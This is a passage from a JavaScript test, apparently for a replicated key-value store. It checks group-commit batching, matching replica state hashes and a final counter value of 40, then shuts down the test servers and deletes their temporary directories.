        .then((r) => { assert.equal(r.status, 200); })
    ));

    const snapP = primary.stateSnapshot();
    const snapA = repA.stateSnapshot();
    const snapB = repB.stateSnapshot();
    assert.ok(snapP.replicatedBatches >= 1, 'Expected multi-node group-commit batching');
    assert.ok(snapP.seq < 40, `Expected coalesced quorum seq < 40, got ${snapP.seq}`);
    assert.equal(snapA.hash, snapP.hash);
    assert.equal(snapB.hash, snapP.hash);
    const valRes = await fetch(pBase, { method: 'POST', headers, body: JSON.stringify(['GET', 'quorum:counter']) });
    assert.equal((await valRes.json()).result, '40');
  } finally {
    for (const s of servers) if (s.listening) await new Promise((resolve) => s.close(resolve));
    await Promise.all(dirs.map((d) => rm(d, { recursive: true, force: true })));
  }
});
